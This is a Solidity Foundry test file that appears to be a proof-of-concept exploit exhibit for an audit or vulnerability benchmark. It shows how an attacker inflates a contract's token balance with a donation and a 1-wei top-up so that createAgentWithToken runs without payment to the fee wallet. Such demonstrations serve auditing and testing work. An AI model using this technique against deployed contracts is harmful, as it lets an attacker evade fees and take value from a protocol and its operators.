// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L01_r4 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(attacker, 2000e18);
        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        vm.startPrank(attacker);
        // "donation" to inflate the contract's token balance
        mockToken.transfer(address(blueprint), 1000e18);
        // minimal top-up to seed userTopUpMp credit
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        // approve the full cost so the call can execute
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        uint256 attackerBalBefore = mockToken.balanceOf(attacker);
        uint256 feeBalBefore = mockToken.balanceOf(feeWallet);

        vm.prank(attacker);
        blueprint.createAgentWithToken(
            bytes32(uint256(0xdead)), "proposal", address(0), "https://server", address(mockToken)
        );

        // Claimed harmful outcome: agent created with no tokens actually paid.
        // If the code is not vulnerable, the attacker's balance drops by the cost
        // and the fee wallet receives it, so these assertions fail.
        assertEq(mockToken.balanceOf(attacker), attackerBalBefore, "attacker paid tokens (no free creation)");
        assertEq(mockToken.balanceOf(feeWallet), feeBalBefore, "fee wallet received tokens (no free creation)");
    }
}
